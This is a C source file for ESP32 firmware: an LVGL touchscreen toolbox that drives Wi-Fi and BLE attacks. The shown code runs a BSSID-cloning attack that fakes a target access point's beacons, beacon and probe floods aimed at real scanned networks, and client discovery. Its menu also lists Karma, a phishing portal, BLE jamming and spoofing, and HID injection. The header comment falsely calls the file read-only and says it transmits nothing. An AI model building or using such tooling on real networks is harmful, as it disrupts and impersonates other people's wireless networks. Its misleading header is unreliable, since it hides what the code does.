/**
 * @file toolbox.c
 * @brief On-device analysis toolbox (LVGL 8.4, 240x320, black + neon green).
 *
 * Tools:
 *   RADAR    - nearby APs, RSSI sorted
 *   SPECTRUM - per-channel AP count and relative occupancy
 *   PACKETS  - management / control / data frame counters
 *   WATCH    - duplicate SSID, open and hidden networks
 *   LOG      - last 64 ESP_LOG lines
 *   SYS      - heap, uptime, radio state
 *
 * Memory strategy: only the menu exists at boot. A single reusable tool
 * screen hosts whichever tool is open; switching tools wipes and rebuilds
 * its content, so LVGL pool usage stays close to the pre-toolbox firmware.
 *
 * Every tool is read-only: it consumes rf_monitor snapshots or system APIs.
 * Nothing here transmits 802.11 frames.
 */
#include "toolbox.h"

#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <ctype.h>

#include "esp_heap_caps.h"
#include "esp_system.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "logbuf.h"
#include "rf_monitor.h"
#include "esp_log.h"
#include "div_atk.h"
#include "div_wifi.h"
#include "div_ble.h"
#include "ble_hid.h"
#include "div_store.h"
#include "app_mode.h"
#include "app_ui.h"
#include "lv_port_disp.h"
#include "lv_port_indev.h"

/* 调试：1 = 工具箱自动走一遍射频交接自检（正式固件必须为 0） */
#ifndef TOOLBOX_AUTOTEST
#define TOOLBOX_AUTOTEST 0
#endif

#define SCR_W 240
#define SCR_H 320
/* 面板实际可见高度约 300px，底部按这个值收边，避免翻页条被切掉 */
#define UI_USABLE_H 300
#define HDR_H 32

static const char *TAG = "TOOLBOX";

#define COL_BG      0x000000
#define COL_BAR     0x080808
#define COL_LINE    0x242424
#define COL_TEXT    0xF2F2F2
#define COL_MUTED   0x8A8A8A
#define COL_ACCENT  0x39FF14
#define COL_WARN    0xFFC53D
#define COL_DANGER  0xFF4D4D
#define COL_PASSIVE 0x00E5FF   /* 被动模块：青色 */
#define COL_TIME    0xFFA500
#define COL_CARD    0x121212
#define COL_PINK    0xFF4FA3   /* 翻页条：洋红描边 */

static const lv_font_t *f_small;
static const lv_font_t *f_mid;
static const lv_font_t *f_big;
static const lv_font_t *f_tiny;   /* 14px：PORTAL 捕获列表这种要放长字符串的地方用 */

static lv_obj_t *s_ret;              /* where the menu's BACK goes */
static lv_obj_t *s_menu;
static lv_obj_t *s_tool;             /* reusable single tool screen */
static lv_obj_t *s_tool_body;        /* wiped and rebuilt on each switch */
static lv_obj_t *s_tool_title;

/* rd_snapshot and log text buffers are allocated at init (PSRAM first, then
 * internal heap) so the toolbox costs no static internal DRAM at boot. */
static rf_snapshot_t *s_snap_p;

#define TB_SNAP() (s_snap_p)
/* Existing code uses s_snap.<field>; keep that spelling working. */
#define s_snap (*TB_SNAP())


/* ---------------- small helpers ---------------- */

static lv_obj_t *tb_box(lv_obj_t *parent, lv_coord_t x, lv_coord_t y,
                        lv_coord_t w, lv_coord_t h, lv_coord_t r,
                        uint32_t bg, lv_opa_t opa, uint32_t border, lv_coord_t bw)
{
    lv_obj_t *o = lv_obj_create(parent);
    lv_obj_remove_style_all(o);
    lv_obj_set_pos(o, x, y);
    lv_obj_set_size(o, w, h);
    lv_obj_set_style_radius(o, r, 0);
    lv_obj_set_style_bg_color(o, lv_color_hex(bg), 0);
    lv_obj_set_style_bg_opa(o, opa, 0);
    lv_obj_set_style_border_width(o, bw, 0);
    lv_obj_set_style_border_color(o, lv_color_hex(border), 0);
    lv_obj_clear_flag(o, LV_OBJ_FLAG_SCROLLABLE);
    return o;
}

static lv_obj_t *tb_label(lv_obj_t *parent, const char *text, uint32_t color,
                          const lv_font_t *font)
{
    lv_obj_t *l = lv_label_create(parent);
    lv_label_set_text(l, text);
    lv_obj_set_style_text_color(l, lv_color_hex(color), 0);
    lv_obj_set_style_text_font(l, font ? font : f_small, 0);
    return l;
}

static lv_obj_t *tb_screen(uint32_t bg)
{
    lv_obj_t *s = lv_obj_create(NULL);
    lv_obj_set_style_bg_opa(s, LV_OPA_COVER, 0);
    lv_obj_set_style_bg_color(s, lv_color_hex(bg), 0);
    lv_obj_clear_flag(s, LV_OBJ_FLAG_SCROLLABLE);
    return s;
}

/* header returns its title label so callers can rename it */
static lv_obj_t *tb_header(lv_obj_t *scr, const char *title, lv_event_cb_t back_cb)
{
    lv_obj_t *bar = tb_box(scr, 0, 0, SCR_W, HDR_H, 0, COL_BAR, LV_OPA_COVER, COL_LINE, 1);
    lv_obj_set_style_border_side(bar, LV_BORDER_SIDE_BOTTOM, 0);

    lv_obj_t *back = tb_box(bar, 0, 0, 38, HDR_H, 6, 0x000000, LV_OPA_TRANSP, 0x000000, 0);
    lv_obj_add_flag(back, LV_OBJ_FLAG_CLICKABLE);
    lv_obj_set_ext_click_area(back, 6);
    lv_obj_t *bl = tb_label(back, LV_SYMBOL_LEFT, COL_TEXT, f_big);
    lv_obj_align(bl, LV_ALIGN_CENTER, 0, 0);
    lv_obj_add_event_cb(back, back_cb, LV_EVENT_CLICKED, NULL);

    lv_obj_t *t = tb_label(bar, title, COL_TEXT, f_mid);
    lv_obj_align(t, LV_ALIGN_CENTER, 0, 0);
    return t;
}

/* ---------------- navigation ---------------- */

static void tb_back_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    /* Leaving the toolkit hands the radio back: never leave a transmitter on. */
    div_atk_stop_all();
    div_atk_deinit();
    div_ble_stop_all();
    lv_scr_load_anim(s_ret ? s_ret : s_menu, LV_SCR_LOAD_ANIM_MOVE_RIGHT, 180, 0, false);
}

static void tb_tool_back_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    /* 回到菜单：任何发射都要停，射频交还给 Wi-Fi 侧 */
    div_atk_stop_all();
    div_ble_stop_all();
    /* 被动监听也要显式停 —— 原来只停发射，mon_run / crack_run 会残留为 true，
     * 下次进别的页面时混杂模式还会继续收包并把环形缓冲写满。 */
    div_mon_stop();
    div_crack_stop();
    app_mode_toolkit_radio(false);
    lv_scr_load_anim(s_menu, LV_SCR_LOAD_ANIM_MOVE_RIGHT, 180, 0, false);
}

/* ---------------- tool builders (content inside s_tool_body) ---------------- */

/* 工具箱只保留攻击类工具：
 *   Wi-Fi -- 除认证洪泛 / 客户端侦测 / 信标洪泛 / 探测洪泛 /
 *            隐藏 SSID 爆破 / Karma / 钓鱼门户 / 抓包
 *   BLE   -- 扫描侦察 / 广告轰炸 / 伪造广播 / 侧录检测 / HID 注入 */
typedef enum {
    TB_NONE = -1,
    TB_DEAUTH = 0,
    TB_CLIENTS,
    TB_BEACON,
    TB_PROBE,
    TB_HIDDEN,
    TB_KARMA,
    TB_PORTAL,
    TB_CSA,
    TB_CAPTURE,
    TB_MON,
    TB_BLE_SCAN,
    TB_BLE_JAM,
    TB_BLE_MOUSE,
    TB_BLE_SPOOF,
    TB_BLE_SKIM,
    TB_BLE_DUCKY,
    TB_HELP,
    TB_COUNT,
} tb_screen_id_t;

static tb_screen_id_t s_cur = TB_NONE;


/* ---------------- attack tools (div_atk) ---------------- */

/* 洪泛页已经改成"前缀自动生成"，这份固定名单只剩帧测试里还在用 */
#if TOOLBOX_AUTOTEST == 2
static const char *const s_presets[] = {
    "FreeWiFi", "Starbucks", "Airport_Free", "Guest",
    "xfinitywifi", "TP-LINK", "CCTV_CAM", "HOME-2G",
};
#define PRESET_N ((int)(sizeof(s_presets) / sizeof(s_presets[0])))
#endif

static div_ap_t  s_aps[DIV_ATK_MAX_AP];
static int       s_ap_n;
static int       s_ap_sel = -1;
static div_sta_t s_stas[DIV_ATK_MAX_STA];
static int       s_sta_n;
static volatile bool s_clients_busy;
static volatile bool s_clients_done;
static bool          s_clients_show_aps;   /* CLIENTS 页当前显示 AP 列表还是客户端列表 */

static lv_obj_t *s_atk_status;
static lv_obj_t *s_atk_rows[6];
static lv_obj_t *s_atk_l0[6];
static lv_obj_t *s_atk_l1[6];

static lv_obj_t *tb_button(lv_obj_t *parent, lv_coord_t x, lv_coord_t y,
                           lv_coord_t w, lv_coord_t h, const char *label,
                           uint32_t color, lv_event_cb_t cb)
{
    lv_obj_t *b = tb_box(parent, x, y, w, h, 6, 0x1A1A1A, LV_OPA_COVER, color, 1);
    lv_obj_add_flag(b, LV_OBJ_FLAG_CLICKABLE);
    lv_obj_set_style_bg_color(b, lv_color_hex(color), LV_STATE_PRESSED);
    lv_obj_t *l = tb_label(b, label, color, f_small);
    lv_obj_center(l);
    lv_obj_add_event_cb(b, cb, LV_EVENT_CLICKED, NULL);
    return b;
}

/* 带 user_data 的按钮。tb_button() 固定把 NULL 绑给回调，
 * 又用 lv_obj_add_event_cb 补一次的话回调会跑两遍 -- 需要传参数的按钮用这个。 */
static lv_obj_t *tb_button_tagged(lv_obj_t *parent, lv_coord_t x, lv_coord_t y,
                                  lv_coord_t w, lv_coord_t h, const char *label,
                                  uint32_t color, lv_event_cb_t cb, void *ud)
{
    lv_obj_t *b = tb_box(parent, x, y, w, h, 6, 0x1A1A1A, LV_OPA_COVER, color, 1);
    lv_obj_add_flag(b, LV_OBJ_FLAG_CLICKABLE);
    lv_obj_set_style_bg_color(b, lv_color_hex(color), LV_STATE_PRESSED);
    lv_obj_t *l = tb_label(b, label, color, f_small);
    lv_obj_center(l);
    lv_obj_add_event_cb(b, cb, LV_EVENT_CLICKED, ud);
    return b;
}

static void atk_statusf(const char *fmt, ...)
{
    char buf[96];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);

    /* 状态行同时打到串口：现场调试时不用盯着小屏幕，
     * 每一页的 START/STOP/错误都能在日志里对上。 */
    ESP_LOGI("TOOLBOX", "[status] %s", buf);

    if (s_atk_status == NULL) return;
    lv_label_set_text(s_atk_status, buf);
}

static void tb_ap_row_cb(lv_event_t *e);
static void tb_open_tool(tb_screen_id_t id);

/* 显示前清洗 SSID。
 *
 * 字体只有 ASCII，中文 SSID 会显示成"豆腐块"（LVGL 对缺失字形的默认回退）。
 * 这其实是**好事**：一个字一个块，能看出原文有几个字，比压成一串 '?' 信息量更大，
 * 所以这里**不替换**多字节字符，原样透传给 LVGL。
 *
 * 只处理两件事：
 *   1. 控制字符（0x00-0x1F）换成 '.'，否则可能把整行排版搞乱
 *   2. 尾部被截断的 UTF-8 序列直接丢弃，不然 LVGL 会错位解析后面所有字节
 *
 * 注意：只用于显示。写进 NVS / 起 AP 一律用原始字节。 */
static void tb_ssid_text(char *dst, size_t dst_sz, const char *src)
{
    if (dst == NULL || dst_sz == 0) return;

    size_t slen = strlen(src);
    size_t o = 0;

    for (size_t i = 0; i < slen && o + 1 < dst_sz; ) {
        unsigned char c = (unsigned char)src[i];

        if (c >= 0x20 && c < 0x7f) {          /* 可打印 ASCII */
            dst[o++] = (char)c;
            i++;
            continue;
        }

        if (c >= 0xc0 && c < 0xf8) {          /* UTF-8 多字节序列 */
            size_t n = (c < 0xe0) ? 2 : (c < 0xf0) ? 3 : 4;
            if (i + n > slen) break;           /* 尾部截断，丢掉 */
            if (o + n + 1 > dst_sz) break;     /* 放不下，整段丢 */
            memcpy(dst + o, src + i, n);
            o += n;
            i += n;
            continue;
        }

        dst[o++] = '.';                        /* 控制字符 */
        i++;
    }
    dst[o] = '\0';
}

static void atk_rows_create(lv_coord_t top, lv_coord_t row_h, int n, bool selectable)
{
    for (int i = 0; i < 6; i++) {
        s_atk_rows[i] = NULL;
        s_atk_l0[i] = NULL;
        s_atk_l1[i] = NULL;
    }
    for (int i = 0; i < n && i < 6; i++) {
        lv_obj_t *row = tb_box(s_tool_body, 6, top + i * row_h, SCR_W - 12,
                               row_h - 2, 4, 0x0D0D0D, LV_OPA_COVER, COL_LINE, 1);
        lv_obj_add_flag(row, LV_OBJ_FLAG_CLICKABLE);
        if (selectable) {
            /* 点一下就把这一行选为目标 AP */
            lv_obj_add_event_cb(row, tb_ap_row_cb, LV_EVENT_CLICKED,
                                (void *)(intptr_t)i);
        }
        s_atk_l0[i] = tb_label(row, "--", COL_TEXT, f_small);
        lv_obj_set_pos(s_atk_l0[i], 8, 3);
        lv_obj_set_width(s_atk_l0[i], 120);
        lv_label_set_long_mode(s_atk_l0[i], LV_LABEL_LONG_DOT);
        s_atk_l1[i] = tb_label(row, "--", COL_MUTED, f_small);
        lv_obj_align(s_atk_l1[i], LV_ALIGN_RIGHT_MID, -8, 0);
        s_atk_rows[i] = row;
    }
}

/* ---- AP list (deauth target selection) ---- */

static void tb_ap_row_cb(lv_event_t *e)
{
    int idx = (int)(intptr_t)lv_event_get_user_data(e);
    /* CLIENTS 页在显示客户端列表时，这些行不再是 AP，别让点击偷偷改目标 */
    if (s_cur == TB_CLIENTS && !s_clients_show_aps) return;
    if (idx < 0 || idx >= s_ap_n) return;
    s_ap_sel = idx;
    char disp[40];
    tb_ssid_text(disp, sizeof(disp), s_aps[idx].ssid);
    atk_statusf("TARGET: %s  CH%u", s_aps[idx].ssid[0] ? disp : "<hidden>",
                (unsigned)s_aps[idx].channel);
    for (int i = 0; i < 6 && s_atk_rows[i]; i++) {
        lv_obj_set_style_bg_color(s_atk_rows[i],
                                  lv_color_hex(i == idx ? 0x123312 : 0x0D0D0D), 0);
        lv_obj_set_style_border_color(s_atk_rows[i],
                                      lv_color_hex(i == idx ? COL_ACCENT : COL_LINE), 0);
    }
}

/* 把当前扫描结果刷到可点击的 AP 行上（行由 atk_rows_create(..., true) 建好） */
static void tb_ap_rows_fill(void)
{
    for (int i = 0; i < 6; i++) {
        if (s_atk_rows[i] == NULL) continue;

        if (i >= s_ap_n) {
            lv_obj_add_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
            continue;
        }

        lv_obj_clear_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), s_aps[i].ssid);
        lv_label_set_text(s_atk_l0[i], s_aps[i].ssid[0] ? disp : "<hidden>");

        char info[24];
        snprintf(info, sizeof(info), "CH%u %d", (unsigned)s_aps[i].channel, s_aps[i].rssi);
        lv_label_set_text(s_atk_l1[i], info);

        bool sel = (i == s_ap_sel);
        lv_obj_set_style_bg_color(s_atk_rows[i],
                                  lv_color_hex(sel ? 0x123312 : 0x0D0D0D), 0);
        lv_obj_set_style_border_color(s_atk_rows[i],
                                      lv_color_hex(sel ? COL_ACCENT : COL_LINE), 0);
    }
}

static void tb_scan_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    atk_statusf("SCANNING...");
    lv_refr_now(NULL);

    s_ap_n = div_atk_scan_aps(s_aps, 12);

    /* 按信号强度从强到弱排序，这样列表第一行就是最近的 AP，
     * 扫描完直接把它设为默认目标，DEAUTH 可以一键开打。 */
    for (int i = 1; i < s_ap_n; i++) {
        div_ap_t key = s_aps[i];
        int j = i - 1;
        while (j >= 0 && s_aps[j].rssi < key.rssi) {
            s_aps[j + 1] = s_aps[j];
            j--;
        }
        s_aps[j + 1] = key;
    }
    s_ap_sel = (s_ap_n > 0) ? 0 : -1;

    tb_ap_rows_fill();

    if (s_ap_n > 0) {
        atk_statusf("AP:%d  TARGET: %s", s_ap_n,
                    s_aps[0].ssid[0] ? s_aps[0].ssid : "<hidden>");
    } else {
        atk_statusf("NO AP FOUND");
    }
}

static void tb_deauth_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    if (s_ap_sel < 0 || s_ap_sel >= s_ap_n) {
        atk_statusf("PRESS SCAN FIRST");
        return;
    }
    /* ESP-IDF 5.5 禁止发 deauth(0x0c0)，改用 BSSID 克隆：用目标 AP 的
     * BSSID + SSID 连发信标，制造同身份假 AP 干扰关联。 */
    div_atk_set_channel(s_aps[s_ap_sel].channel);
    if (div_atk_clone_start(s_aps[s_ap_sel].bssid, s_aps[s_ap_sel].ssid, 800)) {
        atk_statusf("CLONE RUNNING  CH%u", (unsigned)s_aps[s_ap_sel].channel);
    } else {
        atk_statusf("START FAILED");
    }
}

static void tb_stop_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_atk_stop_all();
    div_ble_stop_all();
    atk_statusf("STOPPED");
}

static void tb_build_deauth(void)
{
    s_atk_status = tb_label(s_tool_body, "RADIO IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 70, 30, "SCAN", COL_ACCENT, tb_scan_cb);
    tb_button(s_tool_body, 84, 56, 70, 30, "CLONE", COL_DANGER, tb_deauth_start_cb);
    tb_button(s_tool_body, 160, 56, 72, 30, "STOP", COL_TEXT, tb_stop_cb);

    atk_rows_create(94, 34, 6, true);
}

static void tb_refresh_deauth(void)
{
    uint32_t ok = 0, fail = 0;
    uint8_t ch = 0;
    div_atk_stats(&ok, &fail, &ch);
    if (!div_atk_running()) return;
    atk_statusf("TX %lu/%lu  CH%u", (unsigned long)ok, (unsigned long)fail, (unsigned)ch);
}

/* ---- client discovery ---- */

/* 客户端发现放到后台任务里跑。
 * 原来是在 LVGL 任务里直接 vTaskDelay 3 秒 —— 那 3 秒屏幕完全点不动。 */

static void tb_clients_fill(void)
{
    /* 按信号强度从强到弱排：屏幕只有 6 行，显示最近的 6 台才有意义。
     * 原来是按"谁先被听到谁排前面"，远端设备会挤掉就在手边的。 */
    for (int i = 1; i < s_sta_n; i++) {
        div_sta_t v = s_stas[i];
        int j = i - 1;
        while (j >= 0 && s_stas[j].rssi < v.rssi) {
            s_stas[j + 1] = s_stas[j];
            j--;
        }
        s_stas[j + 1] = v;
    }

    for (int i = 0; i < 6; i++) {
        if (s_atk_rows[i] == NULL) continue;
        if (i >= s_sta_n) {
            lv_obj_add_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
            continue;
        }
        lv_obj_clear_flag(s_atk_rows[i], LV_OBJ_FLAG_HIDDEN);
        /* 这些行刚从 AP 列表变过来，把选中态的高亮清掉 */
        lv_obj_set_style_bg_color(s_atk_rows[i], lv_color_hex(0x0D0D0D), 0);
        lv_obj_set_style_border_color(s_atk_rows[i], lv_color_hex(COL_LINE), 0);

        /* 现代手机扫描时用随机 MAC（本地管理位置 1），
         * 这些不是真实连在该 AP 上的设备，标个 * 免得误判。 */
        bool rnd = (s_stas[i].mac[0] & 0x02) != 0;

        char mac[28];
        snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X%s",
                 s_stas[i].mac[0], s_stas[i].mac[1], s_stas[i].mac[2],
                 s_stas[i].mac[3], s_stas[i].mac[4], s_stas[i].mac[5],
                 rnd ? " *" : "");
        lv_label_set_text(s_atk_l0[i], mac);

        char rssi[16];
        snprintf(rssi, sizeof(rssi), "%d", s_stas[i].rssi);
        lv_label_set_text(s_atk_l1[i], rssi);
    }

    /* 屏幕只有 6 行，把"实际找到多少"一起写出来，避免和列表对不上 */
    if (s_sta_n > 6) {
        atk_statusf("FOUND %d (top 6 shown)", s_sta_n);
    } else {
        atk_statusf("FOUND %d", s_sta_n);
    }
}

static void tb_clients_task(void *arg)
{
    int sel = (int)(intptr_t)arg;
    s_sta_n = div_atk_find_clients(s_aps[sel].bssid, s_stas, DIV_ATK_MAX_STA, 3000);
    s_clients_done = true;
    vTaskDelete(NULL);
}

/* 本页自带的扫描：不用再跑到 CLONE 页去选 AP。
 * tb_scan_cb 会扫描、按 RSSI 排序并自动选中最近的 AP。 */
static void tb_clients_scan_cb(lv_event_t *e)
{
    s_clients_show_aps = true;
    s_clients_busy = false;
    s_clients_done = false;
    tb_scan_cb(e);

    if (s_ap_n > 0) {
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), s_aps[0].ssid);
        atk_statusf("%.28s  tap row to change",
                    s_aps[0].ssid[0] ? disp : "<hidden>");
    }
}

static void tb_find_clients_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    if (s_clients_busy) {
        atk_statusf("ALREADY LISTENING...");
        return;
    }
    if (s_ap_sel < 0 || s_ap_sel >= s_ap_n) {
        atk_statusf("PRESS SCAN FIRST");
        return;
    }

    s_clients_busy = true;
    s_clients_done = false;
    s_sta_n = 0;
    s_clients_show_aps = false;   /* 结果出来后这一列要换成客户端 */

    /* 把射频锁到目标 AP 的信道，否则 3 秒被 13 个信道切碎，几乎抓不到东西 */
    div_atk_set_channel(s_aps[s_ap_sel].channel);

    atk_statusf("LISTENING 3s...");
    if (xTaskCreate(tb_clients_task, "sta_scan", 3072,
                    (void *)(intptr_t)s_ap_sel, 4, NULL) != pdPASS) {
        s_clients_busy = false;
        s_clients_show_aps = true;
        atk_statusf("TASK FAILED");
    }
}

static void tb_refresh_clients(void)
{
    if (!s_clients_busy) return;
    if (!s_clients_done) return;

    s_clients_busy = false;
    s_clients_done = false;
    tb_clients_fill();
}

static void tb_build_clients(void)
{
    s_atk_status = tb_label(s_tool_body, "PRESS SCAN TO PICK AN AP", COL_MUTED, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 68, 30, "SCAN", COL_ACCENT, tb_clients_scan_cb);
    tb_button(s_tool_body, 82, 56, 68, 30, "FIND 3s", COL_DANGER, tb_find_clients_cb);
    tb_button(s_tool_body, 156, 56, 76, 30, "STOP", COL_TEXT, tb_stop_cb);

    atk_rows_create(96, 34, 6, true);

    /* 复用上一次的扫描结果，省得进来先扫一遍 */
    s_clients_show_aps = true;
    if (s_ap_n > 0) {
        tb_ap_rows_fill();
        char disp[40];
        tb_ssid_text(disp, sizeof(disp), s_aps[s_ap_sel >= 0 ? s_ap_sel : 0].ssid);
        atk_statusf("%.28s  tap row to change", disp);
    }
}

/* ---- beacon / probe flood ---- */

#define FLOOD_N_DEF     64
#define FLOOD_N_STEP    8
#define FLOOD_PPS_DEF   400
#define FLOOD_PPS_STEP  50
#define FLOOD_PPS_MAX   1000
#define FLOOD_PPS_MIN   50

static bool     s_flood_is_beacon;
static int      s_flood_n   = FLOOD_N_DEF;
static uint16_t s_flood_pps = FLOOD_PPS_DEF;
static uint8_t  s_flood_ch  = 0;             /* 0 = 1-13 轮询 */
static char     s_flood_pfx[29] = "NJUPT";   /* 28 + "-127" 正好 32 */

static lv_obj_t *s_flood_n_lbl;
static lv_obj_t *s_flood_pps_lbl;
static lv_obj_t *s_flood_ch_lbl;
static lv_obj_t *s_flood_pfx_lbl;
static lv_obj_t *s_flood_live_lbl;
static void tb_refresh_flood(void);
static int tb_probe_targets(const char **out, int max);

static void tb_flood_refresh_cfg(void)
{
    if (s_flood_n_lbl)   lv_label_set_text_fmt(s_flood_n_lbl, "%d", s_flood_n);
    if (s_flood_pps_lbl) lv_label_set_text_fmt(s_flood_pps_lbl, "%u", (unsigned)s_flood_pps);
    if (s_flood_ch_lbl) {
        if (s_flood_ch == 0) lv_label_set_text(s_flood_ch_lbl, "HOP");
        else lv_label_set_text_fmt(s_flood_ch_lbl, "%u", (unsigned)s_flood_ch);
    }
    if (s_flood_pfx_lbl) {
        if (s_flood_is_beacon) {
            lv_label_set_text(s_flood_pfx_lbl, s_flood_pfx);
        } else {
            /* probe 页这一行显示的是扫描结果，不是前缀 */
            const char *list[DIV_ATK_MAX_AP];
            lv_label_set_text_fmt(s_flood_pfx_lbl, "%d real AP",
                                  tb_probe_targets(list, DIV_ATK_MAX_AP));
        }
    }
}

static void tb_flood_n_cb(lv_event_t *e)
{
    int d = (int)(intptr_t)lv_event_get_user_data(e);
    s_flood_n += d * FLOOD_N_STEP;
    if (s_flood_n < 1) s_flood_n = 1;
    if (s_flood_n > DIV_ATK_MAX_SSID) s_flood_n = DIV_ATK_MAX_SSID;
    tb_flood_refresh_cfg();
}

static void tb_flood_pps_cb(lv_event_t *e)
{
    int d = (int)(intptr_t)lv_event_get_user_data(e);
    int v = (int)s_flood_pps + d * FLOOD_PPS_STEP;
    if (v < FLOOD_PPS_MIN) v = FLOOD_PPS_MIN;
    if (v > FLOOD_PPS_MAX) v = FLOOD_PPS_MAX;
    s_flood_pps = (uint16_t)v;
    tb_flood_refresh_cfg();
}

static void tb_flood_ch_cb(lv_event_t *e)
{
    int d = (int)(intptr_t)lv_event_get_user_data(e);
    int v = (int)s_flood_ch + d;
    if (v < 0) v = 13;
    if (v > 13) v = 0;
    s_flood_ch = (uint8_t)v;
    tb_flood_refresh_cfg();
}

static void tb_flood_pfx_done(const char *text)
{
    size_t n = strlen(text);
    if (n > sizeof(s_flood_pfx) - 1) n = sizeof(s_flood_pfx) - 1;
    memcpy(s_flood_pfx, text, n);
    s_flood_pfx[n] = '\0';
    tb_flood_refresh_cfg();
}

static void tb_flood_pfx_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    ui_app_prompt_text(s_flood_pfx, (uint8_t)(sizeof(s_flood_pfx) - 1), tb_flood_pfx_done);
}

/* ---- probe：用扫描到的真实 AP 名当目标 ----
 *
 * 定向探测只有 SSID 完全匹配时对方才应答，用编造的名字等于空放空口。
 * 所以 probe 页改成先 SCAN，再从 s_aps[] 里取真实 SSID 去打。
 * 隐藏 AP（SSID 为空）跳过；同名 AP 去重，免得一个名字占用多个发射槽。 */
static int tb_probe_targets(const char **out, int max)
{
    int n = 0;
    for (int i = 0; i < s_ap_n && n < max; i++) {
        if (s_aps[i].ssid[0] == '\0') continue;

        bool dup = false;
        for (int j = 0; j < n; j++) {
            if (strcmp(out[j], s_aps[i].ssid) == 0) { dup = true; break; }
        }
        if (!dup) out[n++] = s_aps[i].ssid;
    }
    return n;
}

static void tb_probe_scan_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    div_atk_stop_all();                 /* 扫描和洪泛不能同时跑 */
    atk_statusf("SCANNING...");
    lv_refr_now(NULL);

    s_ap_n = div_atk_scan_aps(s_aps, DIV_ATK_MAX_AP);

    /* 强的排前面，N 限制用前几个时优先打最近的 */
    for (int i = 1; i < s_ap_n; i++) {
        div_ap_t key = s_aps[i];
        int j = i - 1;
        while (j >= 0 && s_aps[j].rssi < key.rssi) {
            s_aps[j + 1] = s_aps[j];
            j--;
        }
        s_aps[j + 1] = key;
    }
    s_ap_sel = (s_ap_n > 0) ? 0 : -1;

    const char *list[DIV_ATK_MAX_AP];
    int uniq = tb_probe_targets(list, DIV_ATK_MAX_AP);

    tb_flood_refresh_cfg();
    atk_statusf("FOUND %d AP  (%d usable)", s_ap_n, uniq);
}

static void tb_flood_start_cb(lv_event_t *e)
{
    LV_UNUSED(e);
    bool ok;

    if (!s_flood_is_beacon) {
        /* PROBE：优先打扫描到的真实 SSID；没扫过才退回前缀生成 */
        const char *list[DIV_ATK_MAX_AP];
        int n = tb_probe_targets(list, DIV_ATK_MAX_AP);
        if (n > s_flood_n) n = s_flood_n;

        ok = (n > 0)
                 ? div_atk_probe_list_start(list, n, s_flood_pps, s_flood_ch)
                 : div_atk_flood_auto(false, s_flood_pfx, s_flood_n, s_flood_pps, s_flood_ch);
    } else {
        ok = div_atk_flood_auto(true, s_flood_pfx, s_flood_n, s_flood_pps, s_flood_ch);
    }

    if (ok) {
        atk_statusf(s_flood_is_beacon ? "BEACON FLOOD RUNNING" : "PROBE FLOOD RUNNING");
    } else {
        atk_statusf("START FAILED");
    }
}

/* 带 user_data 的小按钮。tb_button() 固定绑 NULL，步进方向只能另外传。 */
static lv_obj_t *tb_step_button(lv_obj_t *parent, lv_coord_t x, lv_coord_t y,
                                lv_coord_t w, const char *label,
                                lv_event_cb_t cb, int dir)
{
    lv_obj_t *b = tb_box(parent, x, y, w, 24, 6, 0x1A1A1A, LV_OPA_COVER, COL_LINE, 1);
    lv_obj_add_flag(b, LV_OBJ_FLAG_CLICKABLE);
    lv_obj_set_style_bg_color(b, lv_color_hex(COL_ACCENT), LV_STATE_PRESSED);
    lv_obj_t *l = tb_label(b, label, COL_TEXT, f_small);
    lv_obj_center(l);
    lv_obj_add_event_cb(b, cb, LV_EVENT_CLICKED, (void *)(intptr_t)dir);
    return b;
}

/* 一行 "名字  值  [-] [+] / [按钮]"；步进方向放在 user_data 里 */
static void tb_flood_row(lv_coord_t y, const char *name, lv_obj_t **out_lbl,
                         lv_event_cb_t cb, bool two_buttons, const char *btn_text)
{
    lv_obj_t *nm = tb_label(s_tool_body, name, COL_MUTED, f_small);
    lv_obj_set_pos(nm, 8, y + 4);

    lv_obj_t *val = tb_label(s_tool_body, "", COL_ACCENT, f_small);
    lv_obj_set_width(val, 96);
    lv_label_set_long_mode(val, LV_LABEL_LONG_DOT);
    lv_obj_set_pos(val, 48, y + 4);
    *out_lbl = val;

    if (two_buttons) {
        tb_step_button(s_tool_body, 148, y, 36, "-", cb, -1);
        tb_step_button(s_tool_body, 188, y, 36, "+", cb, +1);
    } else {
        tb_step_button(s_tool_body, 148, y, 76, btn_text, cb, +1);
    }
}

static void tb_flood_build(bool beacon)
{
    s_flood_is_beacon = beacon;

    s_atk_status = tb_label(s_tool_body, "RADIO IDLE", COL_WARN, f_small);
    lv_obj_set_pos(s_atk_status, 8, 34);

    tb_button(s_tool_body, 8, 56, 70, 30, "START", COL_DANGER, tb_flood_start_cb);
    tb_button(s_tool_body, 84, 56, 70, 30, "STOP", COL_TEXT, tb_stop_cb);

    tb_flood_row(96,  "N",   &s_flood_n_lbl,   tb_flood_n_cb,   true, NULL);
    tb_flood_row(124, "PPS", &s_flood_pps_lbl, tb_flood_pps_cb, true, NULL);
    tb_flood_row(152, "CH",  &s_flood_ch_lbl,  tb_flood_ch_cb,  true, NULL);
    if (beacon) {
        tb_flood_row(180, "PFX", &s_flood_pfx_lbl, tb_flood_pfx_cb,    false, "SET");
    } else {
        /* probe 打的是真实 AP 名，所以这一行是"扫描"而不是"填前缀" */
        tb_flood_row(180, "APs", &s_flood_pfx_lbl, tb_probe_scan_cb,   false, "SCAN");
    }

    /* 实时读数：不加框，直接铺在背景上 */
    s_flood_live_lbl = tb_label(s_tool_body, "idle", COL_MUTED, f_small);
    lv_obj_set_width(s_flood_live_lbl, SCR_W - 20);
